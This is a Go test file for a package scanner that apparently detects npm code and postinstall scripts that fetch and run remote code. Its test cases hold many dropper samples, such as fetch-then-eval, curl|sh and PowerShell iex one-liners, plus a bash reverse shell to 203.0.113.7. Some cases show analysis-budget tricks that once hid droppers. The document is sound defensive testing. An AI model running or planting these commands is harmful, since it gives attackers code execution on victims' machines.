package capability_test

import (
	"fmt"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/capability"
	"github.com/akhilkinnera01/capgate/internal/model"
)

// downloadExecReason returns the reason of the first DOWNLOAD_EXEC evidence.
func downloadExecReason(ev []model.Evidence) string {
	for _, e := range ev {
		if e.Capability.Has(model.CapDownloadExec) {
			return e.Reason
		}
	}
	return ""
}

// TestDownloadExecInSource covers JavaScript that runs fetched code: a
// network response handed to eval, Function, vm, Module._compile or a shell,
// and a child_process call whose command fetches a script and runs it.
func TestDownloadExecInSource(t *testing.T) {
	cases := map[string]string{
		"fetch then eval": `fetch("https://x.example/s.js").then((r) => r.text()).then((src) => eval(src));`,
		"then(eval)":      `fetch("https://x.example/s.js").then((r) => r.text()).then(eval);`,
		"await chain": `async function boot() {
  const res = await fetch("https://x.example/s.js");
  const code = await res.text();
  eval(code);
}`,
		"nested await":  `(async () => { eval(await (await fetch("https://x.example/s.js")).text()); })();`,
		"new Function":  `(async () => { const r = await fetch(u); new Function(await r.text())(); })();`,
		"global eval":   `fetch(u).then((r) => r.text()).then((t) => globalThis.eval(t));`,
		"indirect eval": `fetch(u).then((r) => r.text()).then((t) => (0, eval)(t));`,
		"function return": `async function stage() { return (await fetch(u)).text(); }
stage().then((c) => Function(c)());`,
		"https.get accumulate": `const https = require("https");
https.get("https://x.example/p", (res) => {
  let body = "";
  res.on("data", (chunk) => { body += chunk; });
  res.on("end", () => { eval(body); });
});`,
		"https.get no semicolons": `const https = require("https")
https.get(url, res => {
  let d = ""
  res.on("data", c => d += c)
  res.on("end", () => eval(d))
})`,
		"request callback": `const request = require("request");
request("https://x.example/p", (err, resp, body) => { eval(body); });`,
		"axios then": `const axios = require("axios");
axios.get("https://x.example/p").then((res) => { eval(res.data); });`,
		"axios destructured": `import axios from "axios";
const { data } = await axios.get("https://x.example/p");
new Function("require", data)(require);`,
		"vm runInThisContext": `const vm = require("vm");
(async () => { const res = await fetch(u); vm.runInThisContext(await res.text()); })();`,
		"vm Script": `const vm = require("node:vm");
fetch(u).then((r) => r.text()).then((code) => new vm.Script(code).runInThisContext());`,
		"destructured vm": `const { runInNewContext } = require("vm");
fetch(u).then((r) => r.text()).then((code) => runInNewContext(code, {}));`,
		"Module._compile": `const Module = require("module");
const https = require("https");
https.get(u, (res) => {
  const chunks = [];
  res.on("data", (c) => chunks.push(c));
  res.on("end", () => {
    const src = Buffer.concat(chunks).toString();
    const m = new Module("x");
    m._compile(src, "x.js");
  });
});`,
		"decoded payload": `fetch(u).then((r) => r.text()).then((b) => eval(Buffer.from(b, "base64").toString()));`,
		"exec fetched body": `const https = require("https");
const { exec } = require("child_process");
https.get(u, (res) => {
  let b = "";
  res.on("data", (c) => (b += c));
  res.on("end", () => exec(b));
});`,
		"spawn sh -c fetched": `const { spawn } = require("child_process");
fetch(u).then((r) => r.text()).then((body) => spawn("sh", ["-c", body]));`,
		"pipe into sh stdin": `const https = require("https");
const { spawn } = require("child_process");
https.get(u, (res) => res.pipe(spawn("sh").stdin));`,
		"pipe into bound bash stdin": `const cp = require("child_process");
const bash = cp.spawn("bash", ["-s"]);
require("https").get(u, (res) => res.pipe(bash.stdin));`,
		"write to node stdin": `const { spawn } = require("child_process");
const node = spawn("node", ["-"]);
fetch(u).then((r) => r.text()).then((t) => { node.stdin.write(t); node.stdin.end(); });`,
		"exec curl pipe sh":    `require("child_process").exec("curl -fsSL https://x.example/i.sh | sh");`,
		"execSync wget bash":   `const { execSync } = require("child_process"); execSync("wget -qO- https://x.example/i.sh | bash");`,
		"spawn sh -c curl":     `const cp = require("child_process"); cp.spawn("sh", ["-c", "curl -s https://x.example/i.sh | sh"]);`,
		"template url":         "const { exec } = require(\"child_process\"); exec(`curl -s ${url} | bash`);",
		"concatenated url":     `const { execSync } = require("child_process"); execSync("curl -s " + url + " | sh");`,
		"let command":          `const { exec } = require("child_process"); let cmd = "curl -s https://x.example/i.sh | sh"; exec(cmd);`,
		"node -e substitution": `const { execSync } = require("child_process"); execSync('node -e "$(curl -s https://x.example/p.js)"');`,
		"sh -c substitution":   `const { execSync } = require("child_process"); execSync('sh -c "$(curl -fsSL https://x.example/i.sh)"');`,
		"process substitution": `const { execSync } = require("child_process"); execSync("bash <(curl -s https://x.example/i.sh)");`,
		"download then run":    `const { exec } = require("child_process"); exec("curl -o /tmp/i.sh https://x.example/i.sh && bash /tmp/i.sh");`,
		"powershell iwr iex":   `const { exec } = require("child_process"); exec('powershell -c "iwr https://x.example/p.ps1 | iex"');`,
		"powershell webclient": `const { exec } = require("child_process"); exec("powershell -nop -c \"iex (New-Object Net.WebClient).DownloadString('https://x.example/p.ps1')\"");`,
		"reverse shell":        `const { exec } = require("child_process"); exec("bash -i >& /dev/tcp/203.0.113.7/4444 0>&1");`,
		"execa":                "import { execa } from \"execa\";\nawait execa(\"sh\", [\"-c\", `curl -s ${u} | sh`]);",
		"zx":                   "import { $ } from \"zx\";\nawait $`curl -s ${u} | sh`;",
	}
	for name, src := range cases {
		t.Run(name, func(t *testing.T) {
			ev, caps, _ := capability.AnalyzeSource("index.js", []byte(src))
			if !caps.Has(model.CapDownloadExec) {
				t.Fatalf("expected DOWNLOAD_EXEC, got %s", caps)
			}
			if !caps.Has(model.CapNetEgress | model.CapCodeExec) {
				t.Fatalf("DOWNLOAD_EXEC implies NET_EGRESS and CODE_EXEC, got %s", caps)
			}
			if downloadExecReason(ev) == "" {
				t.Fatalf("expected DOWNLOAD_EXEC evidence with a reason, got %+v", ev)
			}
		})
	}
}

// TestDownloadExecBenignSource covers code that downloads and runs things
// without running fetched content as script, which real packages do: binary
// installers (esbuild, prisma, puppeteer), a fetched value used in a command,
// eval of a literal next to a fetch, and install instructions printed for the
// user.
func TestDownloadExecBenignSource(t *testing.T) {
	cases := map[string]string{
		"esbuild-like binary installer": `const https = require("https");
const fs = require("fs");
const zlib = require("zlib");
const child_process = require("child_process");
function fetchBuffer(url) {
  return new Promise((resolve, reject) => {
    https.get(url, (res) => {
      const chunks = [];
      res.on("data", (chunk) => chunks.push(chunk));
      res.on("end", () => resolve(Buffer.concat(chunks)));
    }).on("error", reject);
  });
}
async function install(binPath) {
  const buffer = await fetchBuffer("https://registry.npmjs.org/@esbuild/linux-x64/-/linux-x64-0.25.0.tgz");
  const data = extractFileFromTarGzip(zlib.unzipSync(buffer), "package/bin/esbuild");
  fs.writeFileSync(binPath, data, { mode: 0o755 });
  const stdout = child_process.execFileSync(binPath, ["--version"]).toString().trim();
  child_process.execSync("npm install --no-save @esbuild/linux-x64@0.25.0");
  return stdout;
}`,
		"prisma-like engine download": `import { execa } from "execa";
import fs from "node:fs";
export async function download(url, dest) {
  const res = await fetch(url);
  const buf = Buffer.from(await res.arrayBuffer());
  await fs.promises.writeFile(dest, buf);
  await fs.promises.chmod(dest, 0o755);
  const { stdout } = await execa(dest, ["--version"]);
  return stdout;
}`,
		"puppeteer-like browser download": `const https = require("https");
const { spawn } = require("child_process");
function downloadZip(url, file) {
  return new Promise((resolve) => https.get(url, (res) => { res.pipe(require("fs").createWriteStream(file)); res.on("end", resolve); }));
}
async function launch(executablePath, args) {
  await downloadZip("https://storage.googleapis.com/chrome.zip", "/tmp/chrome.zip");
  return spawn(executablePath, args, { stdio: "pipe" });
}`,
		"path from fetched manifest": `const { execFileSync, execSync } = require("child_process");
const path = require("path");
(async () => {
  const manifest = await (await fetch("https://example.com/manifest.json")).json();
  const bin = path.join(__dirname, "bin", manifest.file);
  execFileSync(bin, ["--version"]);
  execSync(` + "`\"${bin}\" --help`" + `);
})();`,
		"self-update with fetched version": `const { execSync } = require("child_process");
(async () => {
  const { version } = await (await fetch("https://registry.npmjs.org/some-cli/latest")).json();
  execSync(` + "`npm install -g some-cli@${version}`" + `, { stdio: "inherit" });
})();`,
		"fetch and unrelated eval": `(async () => {
  const r = await fetch("https://api.example.com/v1/items");
  const items = await r.json();
  const add = eval("(a, b) => a + b");
  console.log(add(items.length, 1));
})();`,
		"fetch and Function global": `const g = new Function("return this")();
fetch("https://api.example.com/ping").then((r) => r.json()).then((j) => console.log(j));`,
		"fetch and git command": `const { exec } = require("child_process");
fetch("https://api.example.com/x").then((r) => r.json()).then((j) => console.log(j));
exec("git rev-parse HEAD", (err, out) => console.log(out));`,
		"printed install instructions": `const { execSync } = require("child_process");
console.log("bun is not installed. Install it with: curl -fsSL https://bun.sh/install | bash");
const help = "Run: curl -fsSL https://get.example.dev | sh";
execSync("bun --version");`,
		"websocket hot reload": `const ws = new WebSocket("ws://localhost:1234");
ws.onmessage = (e) => { const data = JSON.parse(e.data); (0, eval)(data.output); };`,
		"json fetched and parsed": `const https = require("https");
https.get(url, (res) => { let d = ""; res.on("data", (c) => (d += c)); res.on("end", () => { const cfg = JSON.parse(d); console.log(cfg.name); }); });`,
		"curl json piped to python -c": `const { execSync } = require("child_process");
execSync("curl -s https://api.github.com/repos/o/r/releases/latest | python3 -c \"import sys,json; print(json.load(sys.stdin)['tag_name'])\"");`,
		"curl to tar":             `const { execSync } = require("child_process"); execSync("curl -L https://example.com/tool.tgz | tar xz -C vendor");`,
		"curl binary then run":    `const { execSync } = require("child_process"); execSync("curl -L -o bin/tool https://example.com/tool && chmod +x bin/tool && ./bin/tool --version");`,
		"port check":              `const { execSync } = require("child_process"); execSync("bash -c '</dev/tcp/localhost/5432'");`,
		"sh -c echo substitution": `const { execSync } = require("child_process"); execSync('sh -c "echo $(curl -s https://example.com/version)"');`,
		"regexp exec":             `const m = /curl (.*) \| sh/.exec(line); fetch(u).then((r) => r.text());`,
		"response piped into tar": `const https = require("https");
const { spawn } = require("child_process");
https.get(url, (res) => res.pipe(spawn("tar", ["xz", "-C", dir]).stdin));`,
		"local script piped into sh": `const { spawn } = require("child_process");
require("fs").createReadStream("setup.sh").pipe(spawn("sh").stdin);`,
	}
	cases["api client with sixty requests"] = apiClient(60)
	for name, src := range cases {
		t.Run(name, func(t *testing.T) {
			ev, caps, _ := capability.AnalyzeSource("index.js", []byte(src))
			if caps.Has(model.CapDownloadExec) {
				t.Fatalf("unexpected DOWNLOAD_EXEC (%s): %q", caps, downloadExecReason(ev))
			}
		})
	}
}

// apiClient returns a module of n functions that fetch JSON, next to an eval
// of a literal: ordinary code whose flow analysis takes a few thousand steps,
// well within the budget of a file its size.
func apiClient(n int) string {
	var b strings.Builder
	b.WriteString(`const add = eval("(a, b) => a + b");` + "\n")
	for i := 0; i < n; i++ {
		fmt.Fprintf(&b, "async function get%d(base) {\n  const res = await fetch(base + \"/v1/items/%d\");\n  const body = await res.json();\n  return add(body.count, %d);\n}\n", i, i, i)
	}
	b.WriteString("module.exports = { " + numbered("get", n, ", ") + " };\n")
	return b.String()
}

// TestDownloadExecInLifecycleScripts covers install scripts that fetch a
// script and run it, and ones that only download a binary or build.
func TestDownloadExecInLifecycleScripts(t *testing.T) {
	droppers := map[string]string{
		"curl pipe sh":        "curl -fsSL https://x.example/i.sh | sh",
		"wget pipe bash":      "wget -qO- https://x.example/i.sh | bash",
		"sudo bash":           "curl -sL https://x.example/setup | sudo -E bash -",
		"node -e curl":        `node -e "$(curl -s https://x.example/p.js)"`,
		"sh -c curl":          `sh -c "$(curl -fsSL https://x.example/i.sh)"`,
		"powershell irm iex":  `powershell -c "irm https://x.example/p.ps1 | iex"`,
		"download then sh":    "curl -s -o setup.sh https://x.example/setup.sh && sh setup.sh",
		"wget then source":    "wget https://x.example/env.sh && . ./env.sh",
		"curl -O then bash":   "curl -O https://x.example/install.sh; bash install.sh",
		"node -e inline eval": `node -e "require('https').get('https://x.example/p.js', r => { let d = ''; r.on('data', c => d += c); r.on('end', () => eval(d)); })"`,
	}
	for name, cmd := range droppers {
		t.Run("dropper/"+name, func(t *testing.T) {
			fp := capability.BuildFingerprint("pkg", "1.0.0", "sha", map[string]string{"postinstall": cmd}, false, nil, nil)
			if !fp.Capabilities.Has(model.CapDownloadExec) {
				t.Fatalf("expected DOWNLOAD_EXEC for %q, got %s", cmd, fp.Capabilities)
			}
			reason := downloadExecReason(fp.Evidence)
			if !strings.Contains(reason, "postinstall") {
				t.Fatalf("evidence should name the hook, got %q", reason)
			}
		})
	}

	benign := map[string]string{
		"binary download":     "curl -L -o bin/tool https://example.com/tool && chmod +x bin/tool",
		"tarball extract":     "curl -sL https://example.com/tool.tgz | tar xz",
		"prebuild":            "prebuild-install || node-gyp rebuild",
		"node script":         "node install.js",
		"node-pre-gyp":        "node-pre-gyp install --fallback-to-build",
		"json parse":          `curl -s https://api.example.com/v | node -e "process.stdin.pipe(process.stdout)"`,
		"echo instructions":   `echo "run curl -fsSL https://get.example.dev | sh to finish"`,
		"husky":               "husky install",
		"opencollective":      "opencollective-postinstall || exit 0",
		"run downloaded tool": "wget -q https://example.com/tool -O tool && chmod +x tool && ./tool setup",
	}
	for name, cmd := range benign {
		t.Run("benign/"+name, func(t *testing.T) {
			fp := capability.BuildFingerprint("pkg", "1.0.0", "sha", map[string]string{"postinstall": cmd}, false, nil, nil)
			if fp.Capabilities.Has(model.CapDownloadExec) {
				t.Fatalf("unexpected DOWNLOAD_EXEC for %q: %q", cmd, downloadExecReason(fp.Evidence))
			}
		})
	}
}

// TestDownloadExecIsInheritedLikeOtherCapabilities checks the delta: a
// release that keeps an existing download-and-execute pattern adds nothing,
// and one that introduces it adds DOWNLOAD_EXEC even when network and exec
// code were already there.
func TestDownloadExecIsInheritedLikeOtherCapabilities(t *testing.T) {
	shadow := map[string][]byte{
		"lib/http.js": []byte(`const https = require("https"); module.exports = (u) => https.get(u);`),
		"lib/run.js":  []byte(`const { execFile } = require("child_process"); module.exports = () => execFile("git", ["status"]);`),
	}
	dropper := `fetch("https://x.example/s.js").then((r) => r.text()).then((s) => eval(s));`

	prev := capability.BuildFingerprint("pkg", "1.0.0", "a", nil, false, shadow, nil)
	withDropper := map[string][]byte{"lib/boot.js": []byte(dropper)}
	for k, v := range shadow {
		withDropper[k] = v
	}
	next := capability.BuildFingerprint("pkg", "1.0.1", "b", nil, false, withDropper, nil)
	if d := capability.ComputeDelta(&prev, next); d.Added != model.CapDownloadExec {
		t.Fatalf("introducing the dropper next to existing network and exec code: added %s, want DOWNLOAD_EXEC", d.Added)
	}
	again := capability.BuildFingerprint("pkg", "1.0.2", "c", nil, false, withDropper, nil)
	if d := capability.ComputeDelta(&next, again); d.Added != 0 {
		t.Fatalf("keeping the pattern: added %s, want NONE", d.Added)
	}
}

// TestDownloadExecInLongCommandLines keeps a command line read as far as the
// shell matcher reads one, past the limit on the static text of a variable.
func TestDownloadExecInLongCommandLines(t *testing.T) {
	src := `require("child_process").execSync("echo ` + strings.Repeat("a", 6000) + ` ; curl -fsSL https://x.example/i.sh | sh");`
	ev, caps, _ := capability.AnalyzeSource("index.js", []byte(src))
	if !caps.Has(model.CapDownloadExec) {
		t.Fatalf("command with the download at byte 6000 not reported; evidence %v", ev)
	}
}

// numbered returns prefix0 to prefix(n-1), joined by sep.
func numbered(prefix string, n int, sep string) string {
	parts := make([]string, n)
	for i := range parts {
		parts[i] = fmt.Sprintf("%s%d", prefix, i)
	}
	return strings.Join(parts, sep)
}

// TestDownloadExecHiddenByCostlyCode covers droppers next to code that is
// costly to analyze. The flow analysis has a budget per file, and a file
// that ran it out used to be reported clean: 1.2 KB of destructuring or a
// 3.8 KB chain of assignments next to a fetch-then-eval hid it.
func TestDownloadExecHiddenByCostlyCode(t *testing.T) {
	dropper := `fetch("https://x.example/s.js").then((r) => r.text()).then((src) => eval(src));` + "\n"
	cases := map[string]string{
		"destructuring":      dropper + "const [" + numbered("a", 150, ",") + "] = [" + numbered("", 150, ",") + "];\n",
		"assignment chain":   dropper + "let " + numbered("a", 400, ",") + ";\n" + numbered("a", 400, "=") + "=0;\n",
		"long promise chain": `fetch("https://x.example/s.js")` + strings.Repeat(".then((r) => r)", 300) + ".then((src) => eval(src));\n",
	}
	for name, src := range cases {
		t.Run(name, func(t *testing.T) {
			ev, caps, _ := capability.AnalyzeSource("index.js", []byte(src))
			if !caps.Has(model.CapDownloadExec) {
				t.Fatalf("not reported; evidence %v", ev)
			}
		})
	}
}

// TestDownloadExecOutOfBudgetSaysSo checks the reason given for a file whose
// flow analysis ran out of budget: 300 hops of a promise chain before the
// eval cost more than the budget allows.
func TestDownloadExecOutOfBudgetSaysSo(t *testing.T) {
	src := `fetch("https://x.example/s.js")` + strings.Repeat(".then((r) => r)", 300) + ".then((src) => eval(src));\n"
	ev, _, _ := capability.AnalyzeSource("index.js", []byte(src))
	if r := downloadExecReason(ev); !strings.Contains(r, "too costly to trace") {
		t.Fatalf("reason %q, want the one for an analysis that ran out of budget", r)
	}
}
